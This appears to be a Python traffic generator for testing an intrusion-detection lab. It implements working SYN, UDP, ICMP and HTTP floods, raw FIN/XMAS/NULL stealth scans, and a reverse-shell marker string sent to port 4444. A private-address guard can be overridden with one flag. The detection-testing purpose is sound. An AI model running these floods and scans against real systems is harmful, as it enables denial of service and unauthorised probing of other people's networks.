#!/usr/bin/env python3
"""
Controlled Lab Traffic & Attack Payload Generator.

Supports both benign baseline traffic generation (for anomaly baseline training
and false-positive measurement) and controlled lab attack patterns (floods,
stealth flag probes, suspicious C2/reverse-shell patterns) when external tools
like hping3 are unavailable or when L7 HTTP/payload flows are needed.

SAFETY: Intended exclusively for authorized loopback / isolated lab targets.
"""

from __future__ import annotations

import argparse
import http.client
import ipaddress
import os
import random
import socket
import struct
import sys
import threading
import time
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Optional


def is_lab_safe_ip(host: str) -> bool:
    """Return True if host resolves to loopback or RFC1918 private space."""
    try:
        ip_str = socket.gethostbyname(host)
        ip = ipaddress.ip_address(ip_str)
        return ip.is_loopback or ip.is_private
    except Exception:
        return False


def ip_checksum(data: bytes) -> int:
    """Compute standard RFC 1071 16-bit one's complement checksum."""
    if len(data) % 2 == 1:
        data += b"\x00"
    total = 0
    for i in range(0, len(data), 2):
        word = (data[i] << 8) + data[i + 1]
        total += word
        total = (total & 0xFFFF) + (total >> 16)
    return (~total) & 0xFFFF


def build_tcp_packet(src_ip: str, dst_ip: str, src_port: int, dst_port: int, flags: int, seq: int = 1000) -> bytes:
    """Build a raw IPv4 + TCP packet (Linux AF_INET/IPPROTO_RAW)."""
    src_b = socket.inet_aton(src_ip)
    dst_b = socket.inet_aton(dst_ip)

    # IPv4 header (20 bytes)
    ip_ver_ihl = (4 << 4) + 5
    ip_tot_len = 20 + 20
    ip_id = random.randint(1024, 65535)
    ip_hdr = struct.pack(
        "!BBHHHBBH4s4s",
        ip_ver_ihl,
        0,
        ip_tot_len,
        ip_id,
        0,
        64,
        socket.IPPROTO_TCP,
        0,
        src_b,
        dst_b,
    )
    ip_chk = ip_checksum(ip_hdr)
    ip_hdr = struct.pack(
        "!BBHHHBBH4s4s",
        ip_ver_ihl,
        0,
        ip_tot_len,
        ip_id,
        0,
        64,
        socket.IPPROTO_TCP,
        ip_chk,
        src_b,
        dst_b,
    )

    # TCP header (20 bytes)
    data_offset = (5 << 4)
    tcp_hdr_zero = struct.pack(
        "!HHLLBBHHH",
        src_port,
        dst_port,
        seq,
        0,
        data_offset,
        flags,
        65535,
        0,
        0,
    )
    pseudo = struct.pack("!4s4sBBH", src_b, dst_b, 0, socket.IPPROTO_TCP, len(tcp_hdr_zero))
    tcp_chk = ip_checksum(pseudo + tcp_hdr_zero)
    tcp_hdr = struct.pack(
        "!HHLLBBHHH",
        src_port,
        dst_port,
        seq,
        0,
        data_offset,
        flags,
        65535,
        tcp_chk,
        0,
    )
    return ip_hdr + tcp_hdr


def build_icmp_echo(payload_size: int = 56, seq: int = 1) -> bytes:
    """Build an ICMP Echo Request packet."""
    ident = os.getpid() & 0xFFFF
    payload = b"LABTEST-" + (b"A" * max(0, payload_size - 8))
    hdr = struct.pack("!BBHHH", 8, 0, 0, ident, seq)
    chk = ip_checksum(hdr + payload)
    return struct.pack("!BBHHH", 8, 0, chk, ident, seq) + payload


class LabEchoHandler(BaseHTTPRequestHandler):
    """Lightweight HTTP handler for local scan and flood validation."""

    def do_GET(self) -> None:  # noqa: N802
        body = b"OK - IDS Lab Target\n"
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, format: str, *args: object) -> None:  # noqa: A002
        return


def run_local_server(host: str, port: int, duration: int) -> None:
    """Run a temporary local HTTP + TCP listener on port and port+1."""
    http_srv = ThreadingHTTPServer((host, port), LabEchoHandler)
    http_thread = threading.Thread(target=http_srv.serve_forever, daemon=True)
    http_thread.start()

    # Optional C2/reverse-shell demo listener on 4444 (loopback only)
    c2_sock: Optional[socket.socket] = None
    try:
        c2_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        c2_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        c2_sock.bind(("127.0.0.1", 4444))
        c2_sock.listen(5)
        c2_sock.settimeout(0.5)

        def accept_loop() -> None:
            while getattr(accept_loop, "running", True):
                try:
                    conn, _ = c2_sock.accept()
                    conn.recv(1024)
                    conn.close()
                except socket.timeout:
                    continue
                except OSError:
                    break

        accept_loop.running = True
        threading.Thread(target=accept_loop, daemon=True).start()
    except OSError:
        c2_sock = None

    print(f"[lab-target] Listening on http://{host}:{port} for {duration}s", flush=True)
    try:
        time.sleep(duration)
    finally:
        http_srv.shutdown()
        http_srv.server_close()
        if c2_sock is not None:
            c2_sock.close()


def send_raw_tcp_scan(target: str, flags: int, start_port: int, count: int, delay: float) -> None:
    """Send raw TCP packets with custom flags (FIN=0x01, XMAS=0x29, NULL=0x00, SYN=0x02)."""
    dst_ip = socket.gethostbyname(target)
    src_ip = "127.0.0.1" if dst_ip.startswith("127.") else _get_local_ip_for(dst_ip)
    with socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW) as s:
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        for i in range(count):
            dport = start_port + i
            sport = random.randint(40000, 60000)
            pkt = build_tcp_packet(src_ip, dst_ip, sport, dport, flags)
            s.sendto(pkt, (dst_ip, 0))
            if delay > 0:
                time.sleep(delay)


def _get_local_ip_for(dst_ip: str) -> str:
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.connect((dst_ip, 80))
            return s.getsockname()[0]
    except Exception:
        return "127.0.0.1"


def run_udp_flood(target: str, port: int, count: int, delay: float) -> None:
    payload = b"X" * 128
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        for _ in range(count):
            s.sendto(payload, (target, port))
            if delay > 0:
                time.sleep(delay)


def run_icmp_flood(target: str, count: int, payload_size: int, delay: float) -> None:
    dst_ip = socket.gethostbyname(target)
    with socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP) as s:
        for i in range(count):
            pkt = build_icmp_echo(payload_size=payload_size, seq=(i + 1) & 0xFFFF)
            s.sendto(pkt, (dst_ip, 0))
            if delay > 0:
                time.sleep(delay)


def run_http_flood(target: str, port: int, count: int, user_agent: str = "LabLoadTest/1.0") -> None:
    url = f"http://{target}:{port}/"
    for i in range(count):
        req = urllib.request.Request(url, headers={"User-Agent": user_agent})
        try:
            with urllib.request.urlopen(req, timeout=1.5) as resp:
                resp.read(64)
        except Exception:
            pass
        if i % 25 == 0:
            time.sleep(0.01)


def run_suspicious_behavior(target: str, http_port: int) -> None:
    # 1. Suspicious reverse-shell port 4444 + /bin/sh cleartext marker
    try:
        with socket.create_connection((target, 4444), timeout=1.5) as s:
            s.sendall(b"/bin/sh -i\nid\nuid=0(root) gid=0(root)\n")
    except OSError:
        # Even if closed, the outbound SYN to 4444 triggers SID 9000301
        pass

    # 2. Scanner User-Agents + Nmap NSE probe URI
    for ua, path in [
        ("Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)", "/nmaplowercheck123"),
        ("sqlmap/1.7#stable", "/?id=1"),
        ("Nikto/2.1.6", "/admin"),
    ]:
        try:
            conn = http.client.HTTPConnection(target, http_port, timeout=1.5)
            conn.request("GET", path, headers={"User-Agent": ua})
            conn.getresponse().read()
            conn.close()
        except Exception:
            pass

    # 3. Oversized ICMP echo payload (>128 bytes) for tunneling detection
    try:
        run_icmp_flood(target, count=5, payload_size=256, delay=0.05)
    except PermissionError:
        pass

    # 4. Rapid SSH port 22 connection burst (SYN attempts)
    for _ in range(10):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.2)
        try:
            s.connect((target, 22))
        except Exception:
            pass
        finally:
            s.close()


def run_benign_baseline(target: str, http_port: int, duration: int) -> None:
    """Generate steady, low-rate benign HTTP traffic to calibrate baseline."""
    end_t = time.time() + duration
    paths = ["/", "/index.html", "/health", "/api/status"]
    while time.time() < end_t:
        path = random.choice(paths)
        try:
            conn = http.client.HTTPConnection(target, http_port, timeout=1.5)
            conn.request("GET", path, headers={"User-Agent": "Mozilla/5.0 LabBaselineClient"})
            conn.getresponse().read()
            conn.close()
        except Exception:
            pass
        time.sleep(random.uniform(0.25, 0.7))


def main() -> int:
    parser = argparse.ArgumentParser(description="Controlled Lab Traffic & Attack Simulator Helper")
    parser.add_argument(
        "mode",
        choices=[
            "local-server",
            "syn-flood",
            "udp-flood",
            "icmp-flood",
            "http-flood",
            "raw-scan",
            "suspicious",
            "benign",
        ],
    )
    parser.add_argument("--target", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=8888)
    parser.add_argument("--count", type=int, default=200)
    parser.add_argument("--duration", type=int, default=30)
    parser.add_argument("--delay", type=float, default=0.002)
    parser.add_argument("--scan-type", choices=["syn", "fin", "xmas", "null"], default="xmas")
    parser.add_argument("--allow-non-rfc1918", action="store_true")
    args = parser.parse_args()

    if args.mode != "local-server" and not args.allow_non_rfc1918 and not is_lab_safe_ip(args.target):
        print(
            f"REFUSED: Target '{args.target}' is not loopback or RFC1918 private IP. "
            "Pass --allow-non-rfc1918 only for explicitly authorized lab hosts.",
            file=sys.stderr,
        )
        return 2

    if args.mode == "local-server":
        run_local_server(args.target, args.port, args.duration)
    elif args.mode == "syn-flood":
        send_raw_tcp_scan(args.target, 0x02, args.port, args.count, args.delay)
    elif args.mode == "raw-scan":
        flag_map = {"syn": 0x02, "fin": 0x01, "xmas": 0x29, "null": 0x00}
        send_raw_tcp_scan(args.target, flag_map[args.scan_type], 8000, args.count, args.delay)
    elif args.mode == "udp-flood":
        run_udp_flood(args.target, args.port, args.count, args.delay)
    elif args.mode == "icmp-flood":
        run_icmp_flood(args.target, args.count, payload_size=64, delay=args.delay)
    elif args.mode == "http-flood":
        run_http_flood(args.target, args.port, args.count)
    elif args.mode == "suspicious":
        run_suspicious_behavior(args.target, args.port)
    elif args.mode == "benign":
        run_benign_baseline(args.target, args.port, args.duration)

    return 0


if __name__ == "__main__":
    raise SystemExit(main())
